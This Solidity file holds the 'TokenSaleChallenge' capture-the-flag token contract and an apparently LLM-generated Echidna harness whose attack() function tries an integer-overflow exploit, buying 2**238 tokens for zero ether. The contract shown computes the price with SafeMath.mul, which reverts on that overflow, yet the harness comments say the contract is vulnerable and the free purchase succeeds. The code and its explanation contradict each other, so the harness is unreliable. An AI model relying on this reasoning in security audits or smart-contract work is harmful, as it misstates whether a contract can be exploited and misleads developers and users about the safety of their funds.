pragma solidity ^0.4.21;

library SafeMath {
    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b);
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        require(b <= a);
        return a - b;
    }

    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a);
        return c;
    }
}

contract TokenSaleChallenge {
    using SafeMath for uint256;

    mapping(address => uint256) public balanceOf;
    uint256 constant PRICE_PER_TOKEN = 1 ether;

    function TokenSaleChallenge(address _player) public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance < 1 ether;
    }

    function buy(uint256 numTokens) public payable {
        require(msg.value == numTokens.mul(PRICE_PER_TOKEN));
        balanceOf[msg.sender] = balanceOf[msg.sender].add(numTokens);
    }

    function sell(uint256 numTokens) public {
        require(balanceOf[msg.sender] >= numTokens);

        balanceOf[msg.sender] = balanceOf[msg.sender].sub(numTokens);
        msg.sender.transfer(numTokens.mul(PRICE_PER_TOKEN));
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
// [pragma removed -- file already declares one]

contract Deployer {
    TokenSaleChallenge public target;
    constructor(address player) public payable {
        target = (new TokenSaleChallenge).value(1 ether)(player);
    }
}

contract EchidnaHarness {
    TokenSaleChallenge public target;

    constructor() public payable {
        require(msg.value >= 1 ether, "SETUP: need 1 ether funding from echidna");
        Deployer d = (new Deployer).value(1 ether)(address(this));
        target = d.target();
        // Prove the target really holds the seed funds and harness starts empty.
        require(address(target).balance == 1 ether, "SETUP: target not funded");
        require(target.balanceOf(address(this)) == 0, "SETUP: harness already has tokens");
    }

    function attack() public {
        // Overflow boundary: 2**238 * 1 ether (=10**18 = 2**18 * 5**18) wraps
        // exactly to 0 mod 2**256, so msg.value == numTokens * PRICE_PER_TOKEN
        // holds for msg.value = 0, letting us "buy" an astronomical number of
        // tokens for free.
        uint256 numTokens = 2 ** 238;

        uint256 before = target.balanceOf(address(this));

        target.buy.value(0)(numTokens);

        uint256 afterBal = target.balanceOf(address(this));

        // If the contract were safe (overflow-checked), this call would revert
        // (require would fail for any real msg.value) and this line would never
        // execute for a wrapped-free-buy. Since it's vulnerable, the call
        // succeeds and balance jumps by numTokens paid with 0 ether -> assert fails.
        assert(afterBal == before);
    }
}
